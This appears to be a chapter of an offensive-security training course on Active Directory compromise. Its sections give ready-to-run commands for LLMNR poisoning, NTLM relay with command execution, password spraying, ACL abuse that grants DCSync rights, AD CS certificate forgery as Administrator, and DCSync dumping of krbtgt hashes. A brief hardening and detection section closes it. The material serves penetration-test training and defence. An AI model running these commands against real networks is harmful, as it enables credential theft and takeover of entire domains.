---
title: "Active Directory Attacks: Poisoning, ACLs, Trusts & DCSync"
description: "Complete AD exploitation guide: LLMNR/NBT-NS poisoning, SMB/NTLM Relay (ntlmrelayx), password spraying, Kerberos abuse, ACL/delegation attacks, cross-forest trusts, PrintNightmare, PetitPotam, NoPac, AD CS, and DCSync."
chapter: 10
phase: "Active Directory"
difficulty: "advanced"
order: 10
tags: ["active-directory", "ntlmrelayx", "dcsync", "kerberos", "acls", "trusts", "adcs", "coercion"]
relatedLinks:
  - label: "Kerberoasting & AS-REP Roasting (Full Guide)"
    href: "/blog/kerberoasting-and-asrep-roasting/"
  - label: "Forest & Sauna — HTB AD Notes"
    href: "/labs/forest/"
---

## Operational Flow

Most Active Directory compromises follow a repeatable progression: **initial foothold** (poisoning, relay, spraying, GPP) → **privilege escalation inside the domain** (Kerberoasting, ACL abuse, delegation, AD CS) → **domain dominance** (`DCSync`, Golden Ticket, Trust escalation).

---

## 1. Initial Foothold Attacks

### A. LLMNR / NBT-NS / mDNS Poisoning

When DNS fails to resolve a hostname, Windows falls back to local broadcast/multicast queries (**LLMNR**, **NBT-NS**, **mDNS**). An attacker on the same L2 subnet responds, impersonating the requested host to capture **Net-NTLMv2** challenge-response hashes (or relay them).

```bash
# Linux (Responder) — capture hashes without relay
sudo responder -I eth0 -dwv

# Windows (Inveigh)
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y -SMB Y
```

Crack captured Net-NTLMv2 hashes offline with Hashcat mode **`5600`**.

### B. NTLM / SMB Relay (`ntlmrelayx.py`)

Even better than cracking hashes is **relaying live NTLM authentication** to targets with **SMB signing disabled** (or LDAP/AD CS HTTP endpoints without EPA/signing).

```bash
# 1. Build target list of hosts with SMB signing disabled
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# 2. Disable SMB & HTTP servers in /etc/responder/Responder.conf, then run Responder
sudo responder -I eth0 -wv

# 3. Start ntlmrelayx (dump SAM by default, or execute command with -c)
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"
# Or relay to LDAP for Shadow Credentials / RBCD:
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --escalate-user <YOUR_USER>
```

> **Note:** You **cannot** relay NTLM back to the **same host** that initiated authentication (mitigated since MS08-068) unless exploiting a specific protocol reflection vulnerability. Cross-host relaying requires signing/EPA disabled on the destination.

### C. Password Spraying (Lockout-Safe)

Always inspect the lockout threshold (`--pass-pol`) **before** spraying. Spray **1–2 passwords across all users**, then wait past the observation window (`lockout reset time`).

```bash
# NetExec password spray with lockout safety
nxc smb <DC_IP> -u users.txt -p 'Spring2026!' --continue-on-success

# Kerberos-based spray (faster, stealthier, logs fewer 4625 events depending on config)
kerbrute passwordspray --dc <DC_IP> -d corp.local users.txt 'Spring2026!'
```

### D. Kerberoasting & AS-REP Roasting

For complete theory, Windows (`Rubeus`) + Linux (`Impacket`/`nxc`) workflows, cracking modes (`13100`, `19700`, `18200`), and OPSEC details, see the dedicated [Kerberoasting & AS-REP Roasting deep dive](/blog/kerberoasting-and-asrep-roasting/).

---

## 2. ACL Abuse & Shadow Credentials (`bloodyAD` / `PowerView`)

When BloodHound reveals an outbound ACL edge from a principal you control:

```bash
# ForceChangePassword (reset target password)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' set password '<TARGET>' 'NewP@ss2026!'

# AddMember (add controlled user to target group)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add groupMember '<GROUP>' '<USER>'

# GenericAll / GenericWrite -> Shadow Credentials (no password reset, stealthier!)
pywhisker -d corp.local -u '<USER>' -p '<PASS>' --target '<TARGET>' --action add --filename shadow
certipy-ad auth -pfx shadow.pfx -dc-ip <DC_IP>

# Grant DCSync rights via WriteDacl / GenericAll on domain root (e.g. Forest HTB)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add genericAll 'DC=corp,DC=local' '<USER>'
```

---

## 3. Kerberos Delegation & the Double-Hop Problem

Why does the **double-hop problem** happen? When you authenticate to Server A with standard credentials (e.g., WinRM/PowerShell), Server A normally **cannot** reuse your credentials to authenticate onward to Server B. Kerberos Delegation solves that—and creates major attack paths:

| Delegation Type | Key Risk | Exploitation Summary |
|---|---|---|
| **Unconstrained Delegation** | Compromise server = steal TGT of **any** user (incl. Domain Admin!) connecting to it | Coerce DC auth (`PetitPotam`/`PrinterBug`) to capture `DC$` TGT in memory (`Rubeus monitor`) |
| **Constrained Delegation (KCD)** | Host can request ST as any user to listed `msDS-AllowedToDelegateTo` SPNs | `impacket-getST -impersonate Administrator -spn cifs/target.corp.local` |
| **Resource-Based Constrained Delegation (RBCD)** | Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on target computer | Create fake computer account (`addcomputer.py`), delegate to target, impersonate DA via S4U2Self + S4U2Proxy |

---

## 4. Notable AD CVEs & Coercion Primitives

Verify patch status and **authorization scope** before testing any active CVE:

- **PetitPotam (`MS-EFSRPC`)**: Coerces a Domain Controller (or server) to authenticate via NTLM to an attacker-controlled listener—lethal when chained with **AD CS ESC8** (HTTP web enrollment) or **Unconstrained Delegation**.
- **PrintNightmare (`CVE-2021-34527`)**: Remote/local privilege escalation via the Print Spooler (`Spooler` service) loading attacker-controlled DLLs from UNC paths.
- **noPac (`CVE-2021-42278` / `CVE-2021-42287`)**: Computer account `sAMAccountName` spoofing + Kerberos `PAC` confusion allowing a low-priv domain user (with `ms-DS-MachineAccountQuota > 0`) to obtain a Domain Admin ST.
- **AD CS (ESC1–ESC8)**: Misconfigured certificate templates allowing Subject Alternative Name (`SAN`) specification (ESC1) or HTTP relay enrollment (ESC8). Audit rapidly with `certipy-ad find -u '<USER>' -p '<PASS>' -dc-ip <DC_IP> -vulnerable`.

---

## 5. Attacking Domain & Forest Trusts

| Trust Scenario | Mechanism | Attack Vector |
|---|---|---|
| **Child → Parent Domain** | Shared **Enterprise Admins** trust boundary inside same forest | Forge **ExtraSids Golden Ticket** adding `S-1-5-21-<ROOT_DOMAIN_SID>-519` (Enterprise Admins) |
| **Cross-Forest Trust** | Trust key between two separate forests (`SID Filtering` usually enabled) | Enumerate foreign group memberships, shared ACLs, Kerberoast across trust, SQL links |

```powershell
# Enumerate trusts from Windows
Get-DomainTrust
Get-DomainTrustMapping
nltest /domain_trusts /all_trusts
```

---

## 6. DCSync (Domain Replication Rights)

Once you hold `Domain Admin`, `Enterprise Admin`, or `Replicating Directory Changes` + `Replicating Directory Changes All` (`GetChanges` + `GetChangesAll`), impersonate a Domain Controller via `MS-DRSR` to replicate password hashes directly over RPC:

```bash
# Linux (Impacket secretsdump)
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<DC_IP> -just-dc-ntlm
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>

# Windows (Mimikatz)
lsadump::dcsync /domain:corp.local /user:krbtgt
```

---

## 7. AD CS (Certificate Services) Quick Playbook (`certipy-ad`)

Misconfigured **Active Directory Certificate Services (AD CS)** templates are one of the highest-impact escalation vectors in modern HTB, CRTP, and real-world enterprise assessments:

```bash
# Discover vulnerable templates and CA HTTP enrollment endpoints
certipy-ad find -u '<USER>' -p '<PASS>' -dc-ip <DC_IP> -vulnerable -stdout

# ESC1: Enroll as Domain Admin using enrollee-supplied SAN (UPN)
certipy-ad req -u '<USER>' -p '<PASS>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<VULN_TEMPLATE>' -upn 'Administrator@corp.local'

# Authenticate with issued .pfx via PKINIT -> TGT + NT hash (UnPAC-the-Hash)
certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>
```

| Template Flaw | Root Cause | Impact |
|---|---|---|
| **ESC1** | Low-priv enroll + `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` + Client Auth EKU + no Manager Approval | Request cert for **any user** (Domain Admin) |
| **ESC4** | Vulnerable ACL (`WriteDacl`/`WriteOwner`/`GenericAll`) on a certificate template | Modify template into ESC1 and enroll |
| **ESC8** | HTTP Web Enrollment (`/certsrv`) enabled without Extended Protection for Authentication (EPA) | Coerce DC auth (`PetitPotam`) → relay via `ntlmrelayx --adcs` → DC cert → `DCSync` |

---

## 8. OSCP / CRTP Active Directory Set Time-Boxing Strategy

1. **First 15 min**: Scan all hosts in the AD subnet (`nmap -p-` + `-sC -sV`), identify the DC, record **SMB signing**, and add domains to `/etc/hosts`.
2. **Next 30 min**: Enumerate unauthenticated shares/GPP/users (`nxc`, `smbclient`, `kerbrute`), check `GetNPUsers` (AS-REP), and run safe Responder/relay checks if permitted.
3. **Upon first credential**: Immediately run **`bloodhound-python`** + **`nxc smb --shares --pass-pol`** + **`GetUserSPNs`** + **`certipy-ad find`**.
4. **Pivot cleanly**: Every time you compromise a new host, dump local SAM/LSA/DPAPI/browser creds and **immediately spray recovered passwords/hashes across all hosts** (`nxc smb <SUBNET> -u <USER> -H <HASH>`).
5. **Document every flag & screenshot** as you go so reporting takes zero rework.

---

## 9. Defensive Detection & Hardening

- Disable **LLMNR** and **NBT-NS** via GPO; disable **WPAD**.
- **Require SMB Signing** and **LDAP Signing + Channel Binding (EPA)** on all domain hosts.
- Set **`ms-DS-MachineAccountQuota` = `0`** to block arbitrary machine account creation.
- Monitor **Event ID 4662** (directory replication GUIDs `1131f6aa-...` / `1131f6ad-...`) for unauthorized **DCSync**.
- Monitor **Event ID 4769** for RC4 (`0x17`) TGS requests (Kerberoasting) and disable Print Spooler on DCs.

---

## Next Step

After understanding Active Directory compromise, transition to **Chapter 11: AV/EDR Architecture, Evasion & Windows Internals Tradecraft**.
